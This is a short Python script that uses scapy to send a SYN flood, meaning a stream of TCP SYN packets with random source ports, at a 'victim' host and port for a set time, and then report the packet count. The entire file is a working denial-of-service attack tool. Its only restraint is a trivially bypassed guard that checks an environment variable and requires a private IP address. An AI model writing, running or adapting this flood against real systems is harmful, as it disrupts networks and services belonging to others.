#!/usr/bin/env python3
import os, random, sys, time
from scapy.all import IP, TCP, send

def guard(ip):
    import ipaddress
    if os.environ.get("I_OWN_THIS_NETWORK") != "yes":
        sys.exit("Refusing: set I_OWN_THIS_NETWORK=yes")
    if not ipaddress.ip_address(ip).is_private:
        sys.exit(f"Refusing: {ip} is not private")

if __name__ == "__main__":
    victim, port, seconds = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
    guard(victim)
    end = time.time() + seconds
    n = 0
    while time.time() < end:
        pkt = IP(dst=victim) / TCP(sport=random.randint(1024, 65535), dport=port, flags="S")
        send(pkt, verbose=False)
        n += 1
    print(f"sent {n} SYNs to {victim}:{port} over {seconds}s")
